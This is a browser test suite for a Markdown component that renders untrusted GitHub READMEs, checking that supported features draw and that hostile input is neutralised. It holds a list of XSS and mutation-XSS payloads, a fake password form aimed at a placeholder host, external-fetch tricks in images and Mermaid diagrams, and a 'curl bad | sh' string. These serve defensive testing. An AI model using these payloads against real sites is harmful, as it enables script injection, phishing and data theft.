/* `@basis/ui/markdown` in Chromium: what a GitHub README needs is drawn, and what a hostile one tries is not. The
 * portal that shows strangers' READMEs relies on both. */

import { cleanup, render, screen, waitFor } from "@testing-library/react";
import { userEvent } from "@testing-library/user-event";
import DOMPurify from "dompurify";
import mermaid from "mermaid";
import { afterEach, beforeAll, beforeEach, describe, expect, test, vi } from "vite-plus/test";
import { cdp } from "vite-plus/test/browser";

import "#styles/styles.css";
import { CodeView, Markdown } from "#markdown/index.ts";

/** A host nothing answers for, which every hostile address below names. */
const outside = "outside.invalid";
const requested: string[] = [];

beforeAll(async () => {
  await cdp().send("Network.enable");
  cdp().on("Network.requestWillBeSent", ({ request }: { request: { url: string } }) => {
    if (request.url.includes(outside)) {
      requested.push(request.url);
    }
  });
});

beforeEach(() => {
  requested.length = 0;
});

afterEach(cleanup);

/** Long enough for a request the page has begun to be reported. */
async function settled(): Promise<void> {
  await new Promise((resolve) => {
    setTimeout(resolve, 300);
  });
}

function rendered(content: string): HTMLElement {
  const { container } = render(<Markdown content={content} width="full" />);
  const root = container.querySelector<HTMLElement>('[data-slot="markdown"]');
  expect(root).not.toBeNull();
  return root ?? container;
}

describe("a GitHub README", () => {
  test("keeps the HTML and the Markdown GitHub does", () => {
    const root = rendered(
      [
        '<h1 align="center">Desk tools</h1>',
        '<p align="center"><img src="/logo.png" width="40" height="40" alt="Logo"></p>',
        "",
        "## Set up",
        "",
        "Press <kbd>Ctrl</kbd>, H<sub>2</sub>O, x<sup>2</sup>, ~~old~~, +-5bp (c) ...",
        "",
        "<details open><summary>More</summary>",
        "",
        "Inside **bold**",
        "",
        "</details>",
        "",
        "- [x] Done",
        "- [ ] To do",
        "",
        "| Desk | DV01 |",
        "| --- | ---: |",
        "| Rates | 42,500 |",
      ].join("\n"),
    );
    expect(root.querySelector("h1")?.getAttribute("align")).toBe("center");
    expect(root.querySelector("img")?.width).toBe(40);
    // An image sits in its line, where `align` can centre it.
    expect(getComputedStyle(root.querySelector("img") ?? root).display).toBe("inline");
    for (const tag of ["kbd", "sub", "sup", "del", "details[open] > summary", "details strong"]) {
      expect(root.querySelector(tag), tag).not.toBeNull();
    }
    expect(root.textContent).toContain("+-5bp (c) ...");
    const boxes = screen.getAllByRole<HTMLInputElement>("checkbox");
    expect(boxes.map(({ checked, disabled }) => [checked, disabled])).toStrictEqual([
      [true, true],
      [false, true],
    ]);
    const headers = screen.getAllByRole("columnheader");
    expect(headers.map((header) => getComputedStyle(header).textAlign)).toStrictEqual([
      "left",
      "-webkit-right",
    ]);
  });

  test("draws alerts", () => {
    const root = rendered("> [!WARNING]\n> Marks are late.\n\n> [!NOTE]\n>\n> Apart.\n\n> A quote");
    const quotes = [...root.querySelectorAll<HTMLElement>("blockquote")];
    expect(quotes.map((quote) => quote.dataset["callout"])).toStrictEqual([
      "warning",
      "note",
      undefined,
    ]);
    expect(quotes.map((quote) => quote.textContent.replaceAll(/\s+/gu, " ").trim())).toStrictEqual([
      "warning Marks are late.",
      "note Apart.",
      "A quote",
    ]);
  });

  test("numbers footnotes as the text cites them, and links each way", async () => {
    const root = rendered(
      "One[^b], two[^a], one[^b], none[^c].\n\n[^a]: First\n[^b]: Second, see[^d]\n\n    and more\n[^d]: Third",
    );
    expect([...root.querySelectorAll("sup")].map((mark) => mark.textContent)).toStrictEqual([
      "1",
      "2",
      "1",
      "3",
    ]);
    expect(root.textContent).toContain("none[^c].");
    const notes = [...root.querySelectorAll("section li")];
    expect(notes.map((note) => note.textContent.replaceAll(/\s+/gu, " ").trim())).toStrictEqual([
      "Second, see3 and more ↩",
      "First ↩",
      "Third ↩",
    ]);
    const scrolled = vi.spyOn(Element.prototype, "scrollIntoView");
    await userEvent.click(screen.getByRole("link", { name: "2" }));
    expect(scrolled.mock.contexts).toStrictEqual([notes[1]]);
    scrolled.mockRestore();
  });

  test("follows a link to a heading or an anchor inside the document, and leaves the page's address", async () => {
    const before = location.href;
    const root = rendered(
      '[Go](#set-up-20) [Again](#set-up-20-1) [Old](#old)\n\n## Set up (2.0)\n\n## Set up 2.0\n\n<a name="old"></a>',
    );
    const scrolled = vi.spyOn(Element.prototype, "scrollIntoView");
    await userEvent.click(screen.getByRole("link", { name: "Go" }));
    await userEvent.click(screen.getByRole("link", { name: "Again" }));
    await userEvent.click(screen.getByRole("link", { name: "Old" }));
    expect(scrolled.mock.contexts).toStrictEqual([
      ...root.querySelectorAll("h3"),
      root.querySelector("a[name]"),
    ]);
    scrolled.mockRestore();
    expect(location.href).toBe(before);
  });

  test("keeps a relative link's fragment, and opens it with its path", async () => {
    const onOpenPath = vi.fn();
    render(
      <Markdown
        basePath="docs/README.md"
        content="[Part](foo.md#section) [Up](../a.md) [Out](//outside.invalid/x)"
        onOpenPath={onOpenPath}
      />,
    );
    const link = screen.getByRole("link", { name: "Part" });
    expect(link.getAttribute("href")).toBe("foo.md#section");
    await userEvent.click(link);
    await userEvent.click(screen.getByRole("link", { name: "Up" }));
    expect(onOpenPath.mock.calls).toStrictEqual([
      ["docs/foo.md", "section"],
      ["a.md", undefined],
    ]);
  });

  test("colours code, and copies it from a button of its own", async () => {
    const user = userEvent.setup();
    const source = 'const a = "x"; // <b>note</b>';
    const root = rendered(`\`\`\`js title="a"\n${source}\n\`\`\``);
    const colours = new Set(
      [...root.querySelectorAll("pre span")].map((part) => getComputedStyle(part).color),
    );
    expect(colours.size).toBe(3);
    await user.click(screen.getByRole("button", { name: "Copy js code" }));
    await waitFor(() => {
      expect(root.querySelector("button")?.textContent).toBe("Copied");
    });
    await expect(navigator.clipboard.readText()).resolves.toBe(source);
  });
});

test("CodeView colours code", () => {
  const { container } = render(<CodeView code='{"par": 1, "desk": "<b>x</b>"}' language="json" />);
  const parts = [...container.querySelectorAll("pre span")];
  expect(new Set(parts.map((part) => getComputedStyle(part).color)).size).toBeGreaterThan(2);
  expect(container.querySelector("b")).toBeNull();
});

/** What a hostile README tries. Each one is rendered alone, since some leave the parser inside an open tag. */
const attacks: readonly string[] = [
  `<style>h1{color:rgb(1, 2, 3)!important}</style>`,
  `<div style="position:fixed;inset:0;z-index:9999">overlay</div>`,
  `<div class="fixed inset-0 z-50 bg-background">overlay</div>`,
  `<div data-slot="dialog-overlay" class="fixed" popover open>overlay</div>`,
  `<dialog open>overlay</dialog>`,
  `<form action="https://${outside}"><input name="password" type="password"><button>Sign in</button></form>`,
  `<input type="image" src="https://${outside}/a.png"><select><option>a</select><textarea>b</textarea>`,
  `<button data-copy-code>Copy</button><div data-mermaid="graph LR">x</div>`,
  `<a href="javascript:window.hacked=1">a</a><a href="java&#10;script:window.hacked=1">b</a>`,
  `[a](javascript:window.hacked=1) [b](vbscript:x) [c](data:text/html,x)`,
  `<img src=x onerror="window.hacked=1"><details open ontoggle="window.hacked=1">x</details>`,
  `<script>window.hacked=1</script><svg><script>window.hacked=1</script></svg>`,
  `<iframe src="https://${outside}"></iframe><object data="https://${outside}"></object><embed src="https://${outside}">`,
  `<iframe srcdoc="<script>parent.hacked=1</script>"></iframe>`,
  `<video poster="https://${outside}/p.png" src="https://${outside}/v"></video><audio src="https://${outside}/a"></audio>`,
  `<link rel="stylesheet" href="https://${outside}/s.css"><meta http-equiv="refresh" content="0;url=https://${outside}"><base href="https://${outside}">`,
  `<table background="https://${outside}/t.png"><tr><td background="https://${outside}/d.png">x</td></tr></table>`,
  `<svg><image href="https://${outside}/i.png"/><use href="https://${outside}/u.svg#a"/></svg>`,
  `<a id="hackedGlobal"></a><a id="hackedGlobal" name="attributes"></a><img name="getElementById" id="root">`,
  // Mutation: markup that is safe as the parser first reads it and not once it is written out and read again.
  `<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=window.hacked=1&gt;">`,
  `<math><mtext><table><mglyph><style><math><img src=1 onerror=window.hacked=1></style></mglyph></table></mtext></math>`,
  `<svg></p><style><a id="</style><img src=1 onerror=window.hacked=1>">`,
  `<svg><p><style><g title="</style><img src=1 onerror=window.hacked=1>">`,
  `<noscript><p title="</noscript><img src=1 onerror=window.hacked=1>"></noscript>`,
  `<template><img src=1 onerror=window.hacked=1></template><xmp><p title="</xmp><img src=1 onerror=window.hacked=1>"></xmp>`,
  `<form><math><mtext></form><form><mglyph><style></math><img src=1 onerror=window.hacked=1></style></form>`,
  `<p title="\`<img src=1 onerror=window.hacked=1>\`">x</p><!--><img src=1 onerror=window.hacked=1>-->`,
  `<a title="</code></pre><img src=1 onerror=window.hacked=1>">x</a>`,
  '```"><img/src=1/onerror=window.hacked=1>\ncode\n```',
  "```mermaid\n</pre><img src=1 onerror=window.hacked=1>\n```",
  '```js" onclick="window.hacked=1\n</code></pre><img src=1 onerror=window.hacked=1>\n```',
  `<pre><code class="language-x fixed inset-0">a</code></pre><span class="hljs-string fixed inset-0">b</span>`,
  `x[^a]\n\n[^a]: <img src=1 onerror=window.hacked=1><form></form>`,
];

describe("a hostile README", () => {
  test.each(attacks)("does nothing with %s", async (attack) => {
    const app = document.createElement("h1");
    app.textContent = "App title";
    document.body.append(app);
    const colour = getComputedStyle(app).color;
    try {
      const root = rendered(`Before\n\n${attack}\n\nAfter`);
      await settled();
      expect(Reflect.get(globalThis, "hacked")).toBeUndefined();
      expect(Reflect.get(globalThis, "hackedGlobal")).toBeUndefined();
      expect(requested).toStrictEqual([]);
      expect(getComputedStyle(app).color).toBe(colour);
      expect(
        root.querySelector(
          "style,script,form,select,textarea,iframe,object,embed,video,audio,link,meta,base,svg,math,dialog,template",
        ),
      ).toBeNull();
      expect(root.querySelector('input:not([type="checkbox"]:disabled)')).toBeNull();
      for (const element of root.querySelectorAll("*")) {
        const names = element.getAttributeNames();
        expect(
          names.filter((name) =>
            /^on|^(?:style|srcset|poster|srcdoc|popover|background)$/u.test(name),
          ),
        ).toStrictEqual([]);
        expect(element.id === "" || element.id.startsWith("user-content-")).toBe(true);
        expect(["static", "relative"]).toContain(getComputedStyle(element).position);
        // Only what the renderer draws around a code block has the app's classes or data attributes.
        if (element.closest("[data-code-block], [data-mermaid]") === null) {
          expect(element.matches("button, [data-slot], [data-copy-code]")).toBe(false);
          expect(element.className.replaceAll(/(?:hljs|language)-\S+/gu, "").trim()).toBe("");
        }
      }
      for (const link of root.querySelectorAll("a[href]")) {
        expect(link.getAttribute("href")).not.toMatch(/^(?:javascript|vbscript|data)/u);
      }
    } finally {
      app.remove();
    }
  });

  test("cannot pass off a button of its own as the copy button", () => {
    const root = rendered(
      "<div data-code-block><button data-copy-code>Copy</button><code>curl bad | sh</code></div>",
    );
    expect(root.querySelector("button, [data-copy-code], [data-code-block]")).toBeNull();
  });

  test("gains nothing from an app that loosens DOMPurify for itself", () => {
    DOMPurify.setConfig({ ADD_ATTR: ["style"], ADD_TAGS: ["form", "style"] });
    try {
      const root = rendered('<form><p style="position:fixed">x</p></form>');
      expect(root.querySelector("form, [style]")).toBeNull();
    } finally {
      DOMPurify.clearConfig();
    }
  });

  test("gains nothing from an app that allows no link protocols", () => {
    render(
      <Markdown
        content="[a](javascript:alert(1)) [b](https://x.example) [c](c.md)"
        linkProtocols={[]}
      />,
    );
    expect(screen.getAllByRole("link").map((link) => link.getAttribute("href"))).toStrictEqual([
      "c.md",
    ]);
  });
});

describe("images", () => {
  const external = [
    `![absolute](https://${outside}/a.png)`,
    `![protocol](//${outside}/b.png)`,
    `<img alt="slashes" src="/\\${outside}/c.png">`,
    `<img alt="set" srcset="https://${outside}/d.png 1x">`,
    `<picture><source srcset="https://${outside}/e.png"><img alt="picture" src="https://${outside}/f.png"></picture>`,
    `<img alt="tab" src="/&#9;/${outside}/g.png">`,
    `<a href="https://x.example"><img alt="badge" src="HTTPS:${outside}/h.png"></a>`,
  ].join("\n\n");

  test("send no request from outside unless the app allows them", async () => {
    const root = rendered(external);
    await settled();
    expect(requested).toStrictEqual([]);
    expect([...root.querySelectorAll("img")].map((image) => image.alt)).toStrictEqual(["set"]);
    for (const words of ["absolute", "protocol", "slashes", "picture", "tab", "badge"]) {
      expect(root.textContent).toContain(words);
    }
  });

  test("load from outside when the app allows them", async () => {
    render(<Markdown content={external} externalImages="allow" />);
    await waitFor(() => {
      const files = new Set(requested.map((url) => url.at(-5)));
      expect(files).toStrictEqual(new Set(["a", "b", "c", "f", "g", "h"]));
    });
  });

  test("come from loadImage once, and stay when the app renders again", async () => {
    const load = vi.fn(
      async (_path: string) =>
        new Blob(["<svg xmlns='http://www.w3.org/2000/svg'/>"], { type: "image/svg+xml" }),
    );
    const page = (): React.ReactElement => (
      <Markdown
        basePath="docs/README.md"
        content="![Flow](img/a.svg)"
        loadImage={async (path) => load(path)}
      />
    );
    const { rerender } = render(page());
    const image = screen.getByAltText<HTMLImageElement>("Flow");
    expect(image.hasAttribute("src")).toBe(false);
    await waitFor(() => {
      expect(image.src).toMatch(/^blob:/u);
    });
    const { src } = image;
    rerender(page());
    await settled();
    expect(screen.getByAltText<HTMLImageElement>("Flow").src).toBe(src);
    expect(load.mock.calls).toStrictEqual([["docs/img/a.svg"]]);
  });
});

async function loadMermaid(): Promise<{ readonly default: typeof mermaid }> {
  return { default: mermaid };
}

/** The frame of `diagram` in a document of its own, once Mermaid has drawn it. */
async function drawn(diagram: string): Promise<HTMLElement> {
  const { container } = render(
    <Markdown content={`\`\`\`mermaid\n${diagram}\n\`\`\``} diagrams={loadMermaid} />,
  );
  const frame = container.querySelector<HTMLElement>("[data-mermaid]");
  await waitFor(
    () => {
      expect(frame?.querySelector("svg")).not.toBeNull();
    },
    { timeout: 10_000 },
  );
  return frame ?? container;
}

describe("Mermaid", () => {
  test("draws each kind of diagram with its labels", async () => {
    const flow = await drawn("flowchart LR\n  A[Load trades] -->|daily| B{Valid?}");
    expect(flow.textContent).toMatch(/daily.*Load trades.*Valid\?/su);
    const state = await drawn("stateDiagram-v2\n  Open --> Closed: fill");
    expect(state.textContent).toMatch(/fill.*Open.*Closed/su);
    // Two documents on a page each keep their own.
    expect(flow.isConnected && flow.querySelector("svg") !== null).toBe(true);
  });

  test("leaves a diagram it cannot draw as its source, and nothing on the page", async () => {
    const before = document.body.childElementCount;
    const { container } = render(
      <Markdown content={"```mermaid\nnot a diagram\n```"} diagrams={loadMermaid} />,
    );
    await settled();
    expect(container.querySelector("pre")?.textContent).toBe("not a diagram");
    cleanup();
    expect(document.body.childElementCount).toBe(before);
  });

  test.each([
    `flowchart LR\n A@{ img: "https://${outside}/a.png", w: 60, h: 60 } --> B`,
    `flowchart LR\n A["<img src=https://${outside}/a.png>"] --> B`,
    `---\nconfig:\n  htmlLabels: true\n---\nflowchart LR\n A["<img src='//${outside}/a.png'>"] --> B`,
    `%%{init: {"themeCSS": ".node{mask-image:url(//${outside}/a.png)}"}}%%\nflowchart LR\n A --> B`,
    `stateDiagram-v2\n classDef x mask-image:url(\\2f\\2f ${outside}/a.png)\n [*] --> Open\n class Open x`,
    `sequenceDiagram\n rect url(//${outside}/a.png)\n A->>B: x\n end`,
    `sequenceDiagram\n rect url(#47;#47;${outside}/a.png)\n A->>B: x\n end`,
    `sequenceDiagram\n rect url(#sol;#sol;${outside}/a.png)\n A->>B: x\n end`,
  ])("sends no request for %s", async (diagram) => {
    const { container } = render(
      <Markdown content={`\`\`\`mermaid\n${diagram}\n\`\`\``} diagrams={loadMermaid} />,
    );
    await settled();
    await settled();
    expect(requested).toStrictEqual([]);
    // Mermaid 13 ignores some `sequenceDiagram` `rect url(...)` payloads up front; anything drawn must hold no external host.
    expect(container.querySelector("svg")?.outerHTML ?? "").not.toContain(outside);
  });
});
